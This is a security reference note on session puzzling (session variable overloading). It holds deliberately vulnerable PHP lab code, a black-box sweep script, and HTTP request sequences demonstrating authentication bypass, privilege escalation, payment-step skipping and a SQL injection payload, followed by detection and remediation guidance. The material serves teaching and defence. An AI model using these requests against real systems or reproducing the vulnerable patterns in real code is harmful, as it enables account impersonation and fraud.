# Session Puzzling

Session puzzling — OWASP's preferred name is **session variable overloading** — is the flaw where one session key is written by two different flows, so an unauthenticated path can populate the exact state an authenticated path treats as proof of identity.

> [!warning] Authorised use only
> A working session-puzzling chain is a full authentication bypass reached by visiting public pages in an unusual order — no credentials, no exploit payload, nothing that looks like an attack in a log. That makes it easy to trigger accidentally at scale while enumerating, and easy to end up inside a real user's account without meaning to. Test only with written authorisation, keep the accounts you impersonate ones you control, and stop the moment a probe returns another person's data.

---

## Overview

A server-side session is, in almost every framework, an **untyped string-keyed map** with process-wide scope and no ownership rules. Any handler may write any key; any handler may read any key; and nothing records *which flow* put a value there or *what it was supposed to mean*. Session puzzling is what happens when two flows independently decide that `username`, `user_id`, `role`, `verified` or `step` is a sensible name for their own private state.

OWASP defines the vulnerability as occurring when "an application uses the same session variable for more than one purpose", which "allows an attacker to potentially access pages in an unanticipated order so that the session variable is set in one context and then used in another." The OWASP Web Security Testing Guide covers it as **WSTG-SESS-08** and lists four consequences:

1. Bypass authentication enforcement and impersonate legitimate users.
2. Elevate privileges in supposedly secure environments.
3. Skip qualifying phases in multi-phase processes.
4. Execute previously unreachable attacks by manipulating server-side values indirectly.

The canonical example, given by OWASP itself, is the password-recovery page: it stores the identity of the account being recovered in a session variable so it can remember it across steps, and the authenticated area checks "is there an identity variable in the session?" as its access-control test. Neither flow is wrong in isolation. Together they are an authentication bypass reachable by a single unauthenticated `GET`.

The research is Shay Chen's, presented while at Hacktics / Ernst & Young: the whitepaper *Session Puzzles — Indirect Application Attack Vectors* (May 2011) named the class, and *The Boomerang Effect: Using Session Puzzling to Attack Apps from the Backend* (DeepSec 2013) extended it into using session-stored values to reach injection sinks that the front end never exposes.

> [!note] Scope of this note
> [[Session-Fixation]] is about *whose identifier* the session record is reached by. **This note is about what is inside that record and who is allowed to write it.** [[Flow-Order-Bypass]] owns multi-step process ordering as a business-logic class; puzzling is its session-state mechanism. [[Trust-Boundary-Confusion]] owns the general "server trusts data it should not" model.

---

## How It Works

### One key, two writers

Here is the OWASP scenario as running code. The recovery page needs to remember whose account is being recovered:

```php
<?php
// recover.php — public, no authentication required. VULNERABLE.
session_start();
header('Content-Type: text/plain');

$u = $_GET['username'] ?? '';
if ($u !== '') {
    $_SESSION['username'] = $u;                 // "remember who is recovering"
    echo "A recovery question has been sent for: $u\n";
}
```

And the account page needs to know whether the visitor is logged in:

```php
<?php
// account.php — the protected area. VULNERABLE.
session_start();
header('Content-Type: text/plain');

if (!isset($_SESSION['username'])) {            // presence treated as proof of authentication
    http_response_code(302);
    header('Location: /login.php');
    exit("redirected to login\n");
}
echo "Welcome back, {$_SESSION['username']}\n";
echo "Balance: 4,120.00\n";
```

Read either file on its own in a code review and nothing jumps out. The defect exists only in the **relationship** between them, which is why WSTG says black-box discovery "is difficult and requires some luck since every different sequence could lead to a different result", and recommends source review as the reliable method.

### The two conditions

| Condition | Detail |
| --- | --- |
| **Shared key** | Two or more flows write the same session key, with different semantics |
| **Presence-as-proof** | At least one consumer infers a security property from the key's *existence* or *value* rather than from an explicit authentication assertion |

The second condition is the one worth arguing about in a remediation meeting. An application that stores `$_SESSION['auth']['user_id']` only after verifying a password, and checks *that specific structure*, is immune even if fifty other flows write a key called `username`.

### Why frameworks do not prevent it

- **PHP** — `$_SESSION` is a bare superglobal array. No namespacing, no types, no ownership.
- **Java Servlets** — `HttpSession.setAttribute(String, Object)` is the same map with a nicer name; Struts and Spring MVC controllers routinely park form-backing objects in it.
- **ASP.NET** — `Session["key"]`, historically a favourite place for wizard state.
- **Express** — `req.session.whatever`, freely assignable from any middleware or route.
- **Django and Rails** — `request.session[...]` / `session[...]`, both plain dictionaries, though both frameworks store authentication under reserved keys (`_auth_user_id`, `warden.user...`) that application code is unlikely to collide with by accident. Applications that roll their own login lose that protection.

### The five shapes you will meet

| Shape | Unauthenticated writer | Trusting consumer | Result |
| --- | --- | --- | --- |
| **Identity injection** | Password recovery, "check if username exists", invitation acceptance, guest checkout | Access control that tests for an identity key | Authentication bypass |
| **Privilege injection** | Public demo/preview mode, a support-impersonation entry point, a "try as admin" sandbox | Authorisation that reads `role` / `is_admin` from the session | Vertical privilege escalation |
| **Phase skipping** | Step 1 of any wizard that writes `step`, `verified`, `otp_ok`, `payment_confirmed` | Step 3, which checks the flag rather than re-deriving it | Multi-step bypass — MFA, KYC, payment |
| **Backend value injection** | Any flow that stores attacker-controlled text in the session | A later handler that concatenates that value into SQL, a template, a command, or a filename | Second-order injection into a sink with no front-end exposure |
| **Session race** | Two concurrent requests in the same session, one writing and one reading the shared key | The reader observes the writer's half-finished state | Non-deterministic bypass; see the note below |

> [!note] Session race conditions
> Chen's follow-up work paired puzzling with concurrency. In PHP the session file is locked for the duration of a request, which serialises requests in the same session — *until* a handler calls `session_write_close()` to release it early for performance. After that call, a second request in the same session can read or overwrite state mid-flow. Frameworks with non-blocking session stores (Redis without locking, most Node setups) have no such serialisation at all. See [[Race-Conditions-and-TOCTOU]] and [[Limit-Overrun-Races]] for the delivery mechanics.

---

## Finding It

### Grey box first — it is the documented method

WSTG is explicit: "the most effective way to detect these vulnerabilities is via a source code review." Build a key inventory and look for keys with more than one writer.

```bash
#!/usr/bin/env bash
# sesskeys.sh — inventory every session key, where it is WRITTEN and where it is READ.
# A key written by a file reachable without authentication and read by one that gates
# access is a session-puzzling candidate.
echo "== WRITES =="
grep -rnoP '\$_SESSION\[[\x27"]\K[A-Za-z0-9_.]+(?=[\x27"]\]\s*=)' --include='*.php' "${1:-.}" \
  | awk -F: '{print $3"\t"$1":"$2}' | sort
echo "== READS =="
grep -rnoP '\$_SESSION\[[\x27"]\K[A-Za-z0-9_.]+(?=[\x27"]\])' --include='*.php' "${1:-.}" \
  | awk -F: '{print $3"\t"$1":"$2}' | sort -u
```

Run against the lab above it produces exactly the picture you want:

```text
== WRITES ==
username	/tmp/sesslab/recover.php:7
user	    /tmp/sesslab/login_fixed.php:6
user	    /tmp/sesslab/login.php:5
== READS ==
username	/tmp/sesslab/account.php:10
username	/tmp/sesslab/account.php:5
username	/tmp/sesslab/recover.php:7
user	    /tmp/sesslab/whoami.php:5
```

`username` is written in one place — the *public* recovery page — and read by the protected account page. That single line is the finding.

The equivalent greps for other stacks:

```bash
# Java Servlet / Spring
grep -rnoP 'setAttribute\(\s*"\K[A-Za-z0-9_.]+' --include='*.java' .
grep -rnoP 'getAttribute\(\s*"\K[A-Za-z0-9_.]+' --include='*.java' .

# ASP.NET
grep -rnoP 'Session\[\s*"\K[A-Za-z0-9_.]+' --include='*.cs' --include='*.aspx*' .

# Express / Node
grep -rnoP 'req\.session\.\K[A-Za-z0-9_]+' --include='*.js' --include='*.ts' .

# Django / Flask
grep -rnoP '(request\.)?session\[[\x27"]\K[A-Za-z0-9_.]+' --include='*.py' .
```

Then rank: any key whose write set includes a handler that is reachable **before** authentication, and whose read set includes a handler that makes an access-control or workflow decision, goes to the top.

### Black box — a systematic sweep, not luck

The trick is to stop treating each endpoint as independent and start treating the cookie jar as the experiment. One jar, one probe endpoint, one entry point at a time.

```bash
#!/usr/bin/env bash
# puzzle-sweep.sh — for each unauthenticated entry point, visit it in a fresh jar
# and then re-probe a protected endpoint. Any change in the probe response is a lead.
BASE=https://target.example
PROBE=/account            # something that redirects to login when unauthenticated

while read -r ep; do
  jar=$(mktemp)
  curl -s -o /dev/null -c "$jar" -b "$jar" "$BASE$ep"                       # 1. entry point
  code=$(curl -s -o /dev/null -w '%{http_code}' -b "$jar" "$BASE$PROBE")    # 2. probe
  len=$(curl -s -b "$jar" "$BASE$PROBE" | wc -c)
  printf '%-45s probe=%s len=%s\n' "$ep" "$code" "$len"
  rm -f "$jar"
done < entrypoints.txt
```

Baseline the probe with an empty jar first. Every row whose status or length differs from that baseline is a candidate. Feed `entrypoints.txt` from your crawl — [[Identify-Application-Entry-Points]] and [[Analyzing-JavaScript-Files]] are the right sources.

### Which entry points to prioritise

Unauthenticated handlers that plausibly need to *remember something*:

- Password recovery and reset, in every step.
- "Does this username/email exist?" and registration availability checks.
- Registration wizards, especially email/SMS verification steps.
- Invitation and referral acceptance, tenant-join links.
- Guest checkout, quote builders, saved baskets.
- Language, currency, region and A/B-test selectors that persist a preference.
- Public "demo", "preview", "sandbox" or "try it" modes.
- SSO initiation endpoints that stash a `RelayState`, `next`, or IdP hint.
- File-upload wizards that record an upload identifier before the file is claimed.

### Parameter names are a shortcut

Where an entry point takes a parameter whose name matches a session key from your inventory — or simply matches the obvious ones (`username`, `user`, `uid`, `email`, `role`, `step`, `verified`, `org`, `tenant`) — try it directly. `arjun` (installed here) is good at discovering the ones that are not in the HTML:

```bash
arjun -u https://target.example/recover --stable
arjun -u https://target.example/register/step1 -m POST
```

---

## Exploitation

### Verified authentication bypass

Three requests, one cookie jar, no credentials at any point. Produced against the lab code above on PHP 8.4.22:

**1 — the protected page rejects an empty session:**

```http
GET /account.php HTTP/1.1
Host: target
```

```http
HTTP/1.1 302 Found
Location: /login.php

redirected to login
```

**2 — the public recovery page is visited, in the same jar:**

```http
GET /recover.php?username=alice HTTP/1.1
Host: target
Cookie: PHPSESSID=1f0b9c4d2e7a6538bb41c0f9d2a3e5c7
```

```http
HTTP/1.1 200 OK
Content-type: text/plain;charset=UTF-8

A recovery question has been sent for: alice
```

**3 — the protected page, same jar, now serves the account:**

```http
GET /account.php HTTP/1.1
Host: target
Cookie: PHPSESSID=1f0b9c4d2e7a6538bb41c0f9d2a3e5c7
```

```http
HTTP/1.1 200 OK
Content-type: text/plain;charset=UTF-8

Welcome back, alice
Balance: 4,120.00
```

The impersonated account is chosen by the attacker, as a parameter, on a page that exists precisely so that people who cannot log in can use it.

### Privilege escalation variant

Where a public preview mode writes the role:

```http
GET /demo/start?profile=administrator HTTP/1.1
Host: target.example
```

Then any authorisation check of the form `if ($_SESSION['role'] === 'administrator')` is satisfied for the rest of the session. Probe by walking every public endpoint that mentions roles, plans, tiers or profiles, then re-requesting an admin URL in the same jar.

### Phase skipping

Multi-step flows are the richest ground because the flags are explicit by design:

```http
POST /checkout/step1 HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded

payment_confirmed=1&cart=42
```

```http
POST /checkout/complete HTTP/1.1
Host: target.example
Cookie: SID=…

order=42
```

If step 3 trusts `$_SESSION['payment_confirmed']` rather than querying the payment provider, the order completes unpaid. The same pattern defeats MFA (`otp_verified`), identity checks (`kyc_passed`) and email confirmation (`email_verified`). See [[Flow-Order-Bypass]] for the full treatment of ordering flaws and [[2FA-broken-logic]] for the MFA-specific case.

### Backend value injection — the "boomerang"

Once attacker-controlled text is inside the session, it reaches every later handler that reads that key, including ones with no front-end input at all:

```http
GET /recover.php?username=alice'+UNION+SELECT+1,version(),3--+- HTTP/1.1
Host: target.example
```

The recovery page may validate nothing (it only stores the string), while an internal reporting or audit handler later builds `SELECT … WHERE user = '$_SESSION[username]'`. The injection point is the recovery page; the sink is a query the attacker cannot see and no scanner will reach by fuzzing parameters. This is second-order behaviour — see [[Second-Order-SQL-Injection]] and [[Source-to-Sink-Taint-Tracing]] — and the same route applies to template engines ([[Server-Side-Template-Injection(SSTI)]]), file paths ([[Local-File-Inclusion(LFI)]]) and command construction ([[OS-Command-Injection]]).

Practical hint: when a payload in an unauthenticated parameter produces no reaction at all, keep browsing the application in that jar. The response may be several pages away.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Authentication | Complete bypass in the identity-injection shape — the attacker names the account to impersonate |
| Authorisation | Vertical escalation where a public flow writes a role, plan or tenant key |
| Business logic | Payment, MFA, KYC and email-verification phases skipped by writing the flag from step 1 |
| Injection reach | Turns unauthenticated parameters into inputs for backend sinks that have no external interface |
| Detectability | Very low — every request is well-formed and individually authorised; only the *sequence* is anomalous |
| Severity | High to Critical; an unauthenticated impersonation of an arbitrary named account is Critical by any scale |
| Primary CWEs | [CWE-488](https://cwe.mitre.org/data/definitions/488.html), [CWE-841](https://cwe.mitre.org/data/definitions/841.html), [CWE-284](https://cwe.mitre.org/data/definitions/284.html) |
| OWASP WSTG | WSTG-SESS-08 |
| OWASP Top 10 | A01:2021 — Broken Access Control; A04:2021 — Insecure Design |

---

## Detection

Puzzling generates no malformed input, so the only usable signals are about **who wrote what into the session, and in what order**.

### Instrument session writes

Wrap the session store so every write records the handler that made it, then alert on collisions and on privileged keys written from unauthenticated contexts.

```php
<?php
// A minimal audited session wrapper. Log the writer, never the value.
function session_put(string $key, $value, string $flow): void
{
    $prior = $_SESSION['__origin'][$key] ?? null;
    if ($prior !== null && $prior !== $flow) {
        error_log("session-key-collision key=$key first_writer=$prior new_writer=$flow");
    }
    $_SESSION['__origin'][$key] = $flow;
    $_SESSION[$key] = $value;
}
```

`session-key-collision` in a log is a design defect report even when no attacker is involved — which is the point: this finds the bug in CI rather than in a pentest.

### Sequence-level signals

| Signal | Meaning |
| --- | --- |
| A session reaches an authenticated endpoint with no `auth.*` event ever recorded for it | The identity came from somewhere other than the login handler |
| A privilege-bearing key (`role`, `is_admin`, `tenant`) first written by a handler on the unauthenticated route list | Privilege injection in progress |
| A workflow flag (`otp_verified`, `payment_confirmed`) set outside the step that owns it | Phase skipping |
| An unusually long tail of public-endpoint requests in one jar before the first authenticated request | The sweep pattern from the *Finding It* section |
| Recovery or availability-check endpoints called with values that are not plausible usernames (quotes, braces, `{{`, `../`) | Somebody is loading a payload for a downstream sink |

### What does not detect it

Scanners fuzz parameters one endpoint at a time in fresh contexts and therefore cannot see a two-request interaction; WAFs see nothing anomalous because there is nothing anomalous in any single request; and authenticated-only DAST scans skip the unauthenticated entry points that do the writing. Source review and audited session writes are the practical detections.

---

## Remediation

### 1. One variable, one purpose — the OWASP rule

OWASP's own guidance is a single sentence: "Session variables should only be used for a single consistent purpose." Namespacing makes that rule enforceable rather than aspirational:

```php
<?php
// Every flow writes into its own prefix. Collisions become impossible by construction.
$_SESSION['auth']['user_id']      = $userId;      // written ONLY by the login handler
$_SESSION['auth']['authenticated_at'] = time();
$_SESSION['auth']['method']       = 'password+totp';

$_SESSION['pwreset']['username']  = $claimed;     // written ONLY by recovery
$_SESSION['checkout']['step']     = 2;            // written ONLY by checkout
```

### 2. Never infer authentication from presence

Store an explicit assertion and check *that*, including its freshness and its level:

```php
<?php
function require_auth(int $maxAgeSeconds = 3600): int
{
    $a = $_SESSION['auth'] ?? null;
    if (!is_array($a)
        || empty($a['user_id'])
        || !is_int($a['user_id'])
        || empty($a['authenticated_at'])
        || (time() - $a['authenticated_at']) > $maxAgeSeconds) {
        http_response_code(401);
        exit;
    }
    return $a['user_id'];
}
```

`isset($_SESSION['username'])` is the anti-pattern; so are `!empty($_SESSION['user'])`, `$_SESSION['logged_in'] == true` (loose comparison), and anything that treats a *string the user supplied* as an identity.

### 3. Clear the flow namespace on entry and exit

A recovery flow should `unset($_SESSION['pwreset'])` when it starts and when it finishes, successfully or not. Long-lived stale workflow state is what makes a two-week-old abandoned wizard exploitable today.

### 4. Do not keep workflow state in the session at all where you can avoid it

Prefer a short-lived, signed, single-purpose token carried through the flow — an HMAC over `{flow, subject, step, expiry}` — or a server-side workflow record keyed by its own identifier and bound to the session rather than living in it. Both give the state a type, an owner and an expiry that a bare map cannot.

### 5. Re-derive security facts; do not cache them as flags

`payment_confirmed` should be a query against the payment provider or the orders table, not a boolean somebody set earlier. Where caching is unavoidable for performance, cache the *fact plus its provenance* and re-verify before anything irreversible.

### 6. Regenerate the identifier and reset state at every transition

`session_regenerate_id(true)` at login, plus an explicit reset of any pre-authentication namespace, means state accumulated by a public flow cannot survive into the authenticated one. See [[Session-Fixation]].

### 7. Validate on write, not only on read

If `pwreset.username` is going to hold a username, validate it against the username grammar before storing it. This is what stops a stored payload reaching a downstream sink, and it is far more reliable than hoping every future reader escapes correctly.

---

## References

- [OWASP WSTG — 4.6.8 Testing for Session Puzzling (WSTG-SESS-08)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/08-Testing_for_Session_Puzzling)
- [OWASP Community — Session Variable Overloading](https://owasp.org/www-community/vulnerabilities/Session_Variable_Overloading)
- [Shay Chen — *The Boomerang Effect: Using Session Puzzling to Attack Apps from the Backend* (DeepSec 2013, slides)](https://deepsec.net/docs/Slides/2013/DeepSec_2013_Shay_Chen_-_The_Boomerang_Effect_-_Using_Session_Puzzling_To_Attack_Apps_From_The_Backend.pdf)
- [CWE-488 — Exposure of Data Element to Wrong Session](https://cwe.mitre.org/data/definitions/488.html)
- [CWE-841 — Improper Enforcement of Behavioral Workflow](https://cwe.mitre.org/data/definitions/841.html)
- [OWASP Cheat Sheet — Session Management](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [PHP Manual — `session_write_close()` and session locking](https://www.php.net/manual/en/function.session-write-close.php)

---

## Related

- [[Flow-Order-Bypass]] — multi-step process ordering as a business-logic class; puzzling is one of its mechanisms.
- [[Trust-Boundary-Confusion]] — the general model of server-side state the server should not have trusted.
- [[Session-Fixation]] — the identifier-level attack, and the regeneration that also clears pre-auth state.
- [[Session-Management-Vulnerabilities]] — the module's test catalogue, which does not yet cover this case.
- [[Second-Order-SQL-Injection]] — the sink pattern behind the "boomerang" variant.
- [[Source-to-Sink-Taint-Tracing]] — tracing a session-stored value from the public writer to the privileged reader.
- [[Race-Conditions-and-TOCTOU]] — concurrent requests inside one session, and why session locking matters.
- [[2FA-broken-logic]] — MFA flags trusted from the session instead of re-derived.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — where a presence-as-proof check sits in the access-control taxonomy.
- [[Identify-Application-Entry-Points]] — building the unauthenticated entry-point list the sweep needs.
- [[Source-Code-Review-Methodology]] — the grey-box approach WSTG recommends as the reliable detection method.
